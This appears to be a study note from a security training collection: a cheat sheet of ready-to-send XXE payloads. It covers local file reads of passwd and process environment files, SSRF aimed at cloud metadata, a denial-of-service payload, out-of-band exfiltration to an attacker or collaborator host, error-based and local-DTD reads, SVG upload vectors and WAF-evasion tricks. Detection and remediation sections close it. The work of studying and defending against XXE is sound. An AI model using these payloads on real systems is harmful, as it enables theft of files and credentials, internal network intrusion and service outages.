# Payloads

The XML External Entity payload collection for this module — one ready-to-send document per XXE technique, ordered from the simplest in-band file read to the out-of-band and local-DTD tricks needed when the parser gives you nothing back.

> [!warning] Authorized use only
> These documents make a server read its own filesystem, make outbound network connections on your behalf, and in one case deliberately exhaust its memory. Send them only to systems you own or have written authorization to test. The denial-of-service payload in particular can take a production XML endpoint offline.

---

## Overview

XXE happens when an XML parser is allowed to process a `DOCTYPE` declaration that defines an **entity** pointing at an external resource. The parser dutifully fetches that resource and substitutes it into the document, and if any part of that document is echoed back — or if the fetch itself is observable — the attacker has turned the parser into a file reader and an HTTP client.

Every payload below is the same three-line idea with different plumbing:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "<resource>"> ]>
<foo>&xxe;</foo>
```

What changes between techniques is *how you get the answer back*:

| Technique | You get the answer via | Use when |
|---|---|---|
| In-band file read | The HTTP response body | The parsed value is reflected somewhere |
| SSRF | The HTTP response body, or a side effect | You want to reach internal hosts |
| Out-of-band (OOB) | A DNS/HTTP hit on your collaborator | Nothing is reflected |
| OOB with parameter entities | Same, but the entity lives in the DTD | The app rejects entity references in the body |
| OOB exfiltration | Your collaborator's query string | Nothing reflected, but you need file *contents* |
| Error-based | The parser's own error message | No outbound network egress |
| Local DTD repurposing | Error message, using a DTD already on disk | No egress *and* external DTDs are blocked |
| Denial of service | Server stops responding | Availability testing only, with explicit permission |

Reach for this list once you have found an endpoint that accepts XML — a SOAP service, a `Content-Type: application/xml` API, an XML-RPC handler, a SAML assertion, an `.xlsx`/`.docx`/`.svg` upload, or a JSON endpoint that also accepts XML if you change the content type. For the concept, methodology and defences see [[XML-eXternal-entity(XXE)-Injection]]; the labs in this module walk each of these payloads end to end.

---

## How to Use

### Get the document to the parser

The payload must arrive as the *body* of a request the server will parse as XML. Two things trip people up:

1. **Content type.** Many frameworks pick their parser from `Content-Type`. An endpoint that looks JSON-only will often parse XML if you change the header:

```http
POST /api/stock HTTP/1.1
Host: target.lab
Content-Type: application/xml
Content-Length: 128

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

2. **The DOCTYPE must be first.** It goes after the XML declaration and before the root element. A `DOCTYPE` anywhere else is a parse error, not an exploit.

### Put the entity reference where the output is

Replace a value the application *already echoes back* with `&xxe;`. If `productId` is reflected in an error message ("Invalid product ID: 123"), that is your read channel. If nothing is echoed, you are blind — skip to the out-of-band and error-based sections.

### Choose the file you read carefully

`file:///etc/passwd` is the canonical proof because it exists, is readable by every account, and is unmistakable in a response. Better follow-ups once the technique is confirmed:

| Path | Why |
|---|---|
| `file:///etc/hostname` | Short, single line, safe to paste into a report |
| `file:///proc/self/environ` | Environment variables — often contains credentials |
| `file:///proc/self/cmdline` | How the service was launched |
| `file:///etc/passwd` | Proof of arbitrary read; enumerate local users |
| Application config paths | The actual impact — DB credentials, API keys |

> [!note]
> Files containing `<`, `&` or `]]>` break XML parsing when substituted, so a general entity read of a config file often fails silently even though the read succeeded. Use the PHP base64 filter wrapper (`php://filter/convert.base64-encode/resource=...`) on PHP targets, or the OOB exfiltration technique below, to move binary-unsafe content.

### Encoding and evasion

- The `%` that introduces a parameter entity must be written as `&#x25;` when it appears *inside* another entity's value — this is why the OOB exfiltration payloads look so dense. It is not obfuscation; it is required by the XML specification.
- Some WAFs match on the literal string `DOCTYPE` or `SYSTEM`. XML allows a UTF-16 encoded document; re-encoding the whole body as UTF-16 with `<?xml version="1.0" encoding="UTF-16"?>` defeats byte-level signature matching on parsers that honour the declaration.
- Where `SYSTEM` is filtered, `PUBLIC "-//x//y" "http://..."` takes the same external identifier and is often missed.
- Where the DOCTYPE is stripped from the body, look for an upload path instead — an `.svg`, `.xlsx` or `.docx` carries its own XML that the server parses later.

---

## In-Band: External Entity Referencing an Attacker Host

The basic reachability test. If the parser fetches your URL, you own an SSRF primitive at minimum.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "http://attacker.com/sensitive-file.txt">
]>
<foo>&xxe;</foo>
```

Replace `attacker.com` with a host you control and watch its access log. A hit proves external entity resolution is enabled; the response body proves the fetched content is reflected.

---

## In-Band: Local File Disclosure

The headline XXE finding. `file://` instead of `http://`.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

On Windows, substitute `file:///c:/windows/win.ini` — small, always present, and unambiguous. Walk this end to end in [[Lab-Exploiting-XXE-using-External-entities]].

---

## In-Band: Server-Side Request Forgery

The same external entity aimed at the internal network rather than at a file. The parser makes the request from inside the perimeter, so it reaches hosts and ports your own client cannot.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "http://internal-server.com/secret-page">
]>
<foo>&xxe;</foo>
```

High-value targets for the URL: cloud instance metadata (`http://169.254.169.254/...`), internal admin panels, unauthenticated service ports. The full target list lives in [[Server-Side-Request-Forgery-(SSRF)-Payloads]]; the worked XXE-to-SSRF path is [[Lab-Exploiting-XXE-to-perform-SSRF-attacks]].

---

## Denial of Service via Blocking Read

Pointing an entity at a never-ending pseudo-device makes the parser block forever while it tries to read an infinite stream, consuming a worker thread and, on some parsers, unbounded memory.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///dev/random">
]>
<foo>&xxe;</foo>
```

> [!warning]
> This will hang or kill the target process. Do not send it without explicit written permission covering availability testing, and never against production. The entity-expansion variant of the same goal — which needs no external entities at all — is [[Billion-Laughs-Attack]].

---

## Blind XXE: Detecting via Out-of-Band Interaction

Nothing is reflected, so you stop trying to *read* the answer and instead prove the parser reached out. The entity is still referenced from the document body.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://test.burpcollaborator.net"> ]>
<stockCheck>
<productId>&xxe;</productId>
<storeId>1</storedId>
</stockCheck>
```

A DNS lookup or an HTTP hit on your collaborator domain is the finding. Substitute your own collaborator or a domain whose authoritative DNS logs you can read. Worked through in [[Lab-Blind-XXE-with-out-of-band-interaction]].

---

## Blind XXE: Out-of-Band with Application Filtering

When the application validates the document against a schema, or rejects entity references inside element content, a **general** entity in the body fails. A **parameter** entity (`%`) is declared and referenced entirely within the DTD, so it never touches the body the application inspects.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://test.burpcollaborator.net"> %xxe; ]>
```

The same parameter-entity DTD prepended to a document whose body is completely ordinary — the `productId` value is a plain `1`, so any schema validation passes:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://test.burpcollaborator.net"> %xxe; ]>
<stockCheck>
<productId>1</productId>
<storeId>1</storedId>
</stockCheck>
```

The `%xxe;` immediately after the declaration is what forces resolution. See [[Lab-Blind-XXE-with-out-of-band-interaction-via-XML-parameter-entities]].

---

## Blind XXE: Exfiltrating Data Out-of-Band

The technique that turns a blind interaction into an actual file read. Three moving parts:

1. `%file` reads the target file into a parameter entity.
2. `%eval` is a parameter entity whose *value is another entity declaration* — one that embeds `%file;` in a URL.
3. Referencing `%eval;` defines `%exfiltrate`, and referencing `%exfiltrate;` makes the request, carrying the file contents in the query string.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://test.burpcollaborator.net/?x=%file;'>">
%eval;
%exfiltrate;
]>
```

`&#x25;` is a literal `%` — required because a bare `%` inside an entity value would be parsed as a parameter-entity reference at declaration time rather than at use time.

Practical constraints:

- Read **single-line** files (`/etc/hostname`, not `/etc/passwd`) — newlines and other characters illegal in a URL will break the fetch.
- Many parsers refuse to define entities inside the internal subset like this. When that happens, host the two middle lines in an external DTD on your own server and pull it in with `<!ENTITY % dtd SYSTEM "http://you/evil.dtd"> %dtd;`. That is the path taken in [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]].

---

## Blind XXE: Retrieving Data via Error Messages

No outbound network needed. The trick is to build a URL that is guaranteed to fail, with the file's contents embedded in it — the parser then prints the whole failed path in its error message.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
]>
```

The response contains something like `java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash ...` — the file contents delivered inside the exception. This only works when the application returns parser errors to the client, which is itself the enabling misconfiguration. See [[Lab-Exploiting-blind-XXE-to-retrieve-data-via-error-messages]].

---

## Blind XXE by Repurposing a Local DTD

The hardest case: no reflection, no egress, and the parser refuses external DTDs. The answer is that it will still load a DTD from the **local disk** — and Linux systems ship plenty. You redefine one of the parameter entities that the local DTD already declares, replacing it with the error-based payload above.

```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

Reading it:

- `docbookx.dtd` ships with the GNOME `yelp` help browser and declares a parameter entity named `ISOamso`.
- You redefine `ISOamso` *before* loading the DTD; XML's first-declaration-wins rule for parameter entities means your version is the one used.
- The nesting requires three levels of escaping: `&#x25;` is `%`, `&#x26;#x25;` is the text `&#x25;` (which becomes `%` one level deeper), and `&#x27;` is `'`.

Finding a usable local DTD is the real work. Candidates vary by distribution and installed packages; enumerate them with the file-read primitive if you have one, or try known paths one at a time and watch for the parse behaviour to change.

---

## Exploiting XXE via Image File Upload

An SVG is an XML document, so any endpoint that accepts SVG — avatar uploads, "convert to PNG" services, chart importers, thumbnail generators — hands your XML straight to a parser. The rendered output carries the file contents as visible text.

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>
```

Upload it and look at the resulting image. Keep the file short and single-line — `/etc/hostname` renders in one line inside a 128px box, `/etc/passwd` does not.

The same idea applies to any XML-backed office format: `.docx`, `.xlsx` and `.pptx` are ZIP archives of XML parts, and injecting a DOCTYPE into `[Content_Types].xml` or `word/document.xml` reaches the server-side document parser.

---

## Detection

What this traffic looks like to a defender:

- **`<!DOCTYPE` or `<!ENTITY` in a request body.** Legitimate application XML almost never carries an internal DTD subset. This is the single highest-fidelity signature available and it is cheap to alert on at the WAF or in the application's own request logging.
- **`SYSTEM` or `PUBLIC` keywords** alongside a `file://`, `http://`, `php://` or `expect://` scheme in a body. Same rationale.
- **Outbound connections from an XML-parsing service.** An application server that suddenly resolves and connects to an external domain during a request is anomalous. DNS logs catch the OOB techniques even when HTTP egress is blocked, because entity resolution triggers a lookup first.
- **Requests to `169.254.169.254` from application workloads.** Cloud metadata access from a process that has no reason to touch it, especially in a request-handling code path.
- **Parser exception spikes.** `FileNotFoundException`, `XMLStreamException`, `SAXParseException` mentioning `/nonexistent/` or containing filesystem content is the error-based technique firing. Any exception message that appears to contain `/etc/passwd` content should page someone.
- **Local DTD reads.** Access to `/usr/share/yelp/dtd/docbookx.dtd` or similar packaged DTD files by a web application user is not normal operational behaviour. File-integrity and audit rules on `/usr/share/*/dtd/` catch the local-DTD technique specifically.
- **Reads of `/proc/self/environ` or `/proc/self/cmdline`** by the web process, from a request-handling thread.
- **Uploaded SVG/Office files containing a DOCTYPE** — scan on ingest, before the file reaches any parser.

---

## Remediation

The entire class disappears when the parser is told not to process DTDs. In priority order:

1. **Disable DTD processing entirely.** This is the complete fix and it costs nothing, because almost no application legitimately needs an inline DTD. Every payload on this page becomes a parse error.

```java
// Java — the recommended configuration.
DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
f.setXIncludeAware(false);
f.setExpandEntityReferences(false);
```

```python
# Python — parse with defusedxml instead of the stdlib parsers.
import defusedxml.ElementTree as ET
tree = ET.parse("untrusted.xml")   # raises EntitiesForbidden on a DTD subset
```

```php
<?php
// PHP / libxml — do not opt in to the dangerous flags.
// Never pass LIBXML_NOENT (substitutes entities), LIBXML_DTDLOAD, or LIBXML_PARSEHUGE.
$doc = new DOMDocument();
$doc->loadXML($xml, LIBXML_NONET);   // LIBXML_NONET blocks network access during parsing
```

2. **If a DTD is genuinely required, disable external entities and external DTD loading** (`http://xml.org/sax/features/external-general-entities` and `.../external-parameter-entities` set to `false`, plus the `accessExternalDTD` / `accessExternalSchema` properties set to the empty string in Java). This still leaves entity-expansion DoS open — cap expansion depth too.
3. **Use a modern parser and keep it patched.** Current libxml2 and current CPython both enforce an entity-amplification limit by default and refuse the expansion payloads out of the box — verified against the toolchain on this machine in [[Billion-Laughs-Attack]]. Older and embedded parsers do not, so pin the version you actually ship.
4. **Block network egress from parsing workloads.** Deny outbound HTTP and DNS from application servers except to an allowlist. This neutralises every out-of-band technique on this page and is the control that stops exfiltration even when the parser is misconfigured.
5. **Return generic errors.** Never send parser exception text to the client. The error-based and local-DTD techniques exist entirely because that message is a read channel.
6. **Treat uploads as hostile XML.** Reject or rewrite SVG; unzip and inspect Office documents before parsing; convert images through a renderer that does not evaluate DTDs.
7. **Run parsers with least privilege**, so that even a successful `file://` read finds nothing worth having — no credentials on disk, no readable secrets in the process environment.

---

## References

- OWASP XML External Entity Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html>
- PortSwigger Web Security Academy — XML external entity (XXE) injection — <https://portswigger.net/web-security/xxe>
- PortSwigger — Blind XXE with out-of-band interaction — <https://portswigger.net/web-security/xxe/blind>
- OWASP Web Security Testing Guide — Testing for XML Injection — <https://owasp.org/www-project-web-security-testing-guide/>
- CWE-611: Improper Restriction of XML External Entity Reference — <https://cwe.mitre.org/data/definitions/611.html>
- defusedxml — <https://pypi.org/project/defusedxml/>

---

## Related
- [[XML-eXternal-entity(XXE)-Injection]] — the parent concept, methodology and defences.
- [[Billion-Laughs-Attack]] — the entity-expansion DoS payload, which needs no external entities.
- [[Lab-Exploiting-XXE-using-External-entities]] — worked in-band file-read lab.
- [[Lab-Exploiting-XXE-to-perform-SSRF-attacks]] — worked XXE-to-SSRF lab.
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — worked blind detection lab.
- [[Lab-Blind-XXE-with-out-of-band-interaction-via-XML-parameter-entities]] — parameter-entity variant lab.
- [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]] — worked OOB exfiltration lab.
- [[Lab-Exploiting-blind-XXE-to-retrieve-data-via-error-messages]] — worked error-based lab.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — internal targets to aim the SSRF entity at.
